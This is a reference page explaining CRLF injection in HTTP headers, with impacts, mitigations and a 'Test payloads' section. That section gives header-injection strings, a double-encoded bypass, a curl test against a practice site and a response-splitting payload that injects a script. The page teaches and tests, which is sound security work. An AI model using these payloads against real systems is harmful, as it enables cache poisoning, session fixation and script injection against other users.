[Home](../README.md) / [All topics](README.md) / Injection

# CRLF injection

| At a glance | |
|---|---|
| **What it means** | Hidden line breaks add extra lines to a server's reply. |
| **What can go wrong** | False headers or pages are added to the reply, and caches can store them. |
| **Best fix** | Remove or reject `\r` and `\n` in anything that goes into a header. |

**Go to:** [What it is](#what-it-is) · [Impact](#impact) · [Test payloads](#test-payloads) · [To read](#to-read) · [Mitigation](#mitigation)

## What it is

HTTP uses a carriage return and a line feed (`%0d%0a`) to separate headers. If user input reaches a header without cleaning, an attacker can add new lines.

## Impact

- **Response splitting and cache poisoning:** a proxy stores a harmful reply for other users.
- **Reflected XSS:** a script is added to the body.
- **Session fixation:** a `Set-Cookie` header is added.
- **Log forging:** false entries are written to the logs.
- **Filter bypass:** proxies, load balancers and firewalls misread the message.

## Test payloads

Add a header or cookie:

```text
%0D%0AX-Test:%20CRLFTEST
%0D%0ASet-Cookie:%20CRLFTEST=1
/%0Acrlfi:cappriciosec
```

Encoded twice, for filters that decode once:

```text
%250D%250A
```

With curl, against a public practice site:

```bash
curl -X GET "http://testphp.vulnweb.com/artists.php?artist=1%0D%0AX-Test:%20CRLFTEST" -i -k
```

Add a full second response that shows an alert:

```text
%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2025%0d%0a%0d%0a%3Cscript%3Ealert(1)%3C/script%3E
```

## To read

- [CRLFsuite, a CRLF injection scanner](https://medium.com/@aswinchandran274/crlfsuite-crlf-injection-scanner-54a29f7ff86a)

## Mitigation

- Remove or reject `\r` and `\n` in anything that goes into a header.
- Use the framework's own functions for headers, cookies and redirects.
- Encode user input before writing it to logs.
- Keep servers and proxies updated.

---

Previous: [Server-side template injection (SSTI)](16-ssti.md) | Next: [DDL hijacking](18-ddl-hijacking.md)
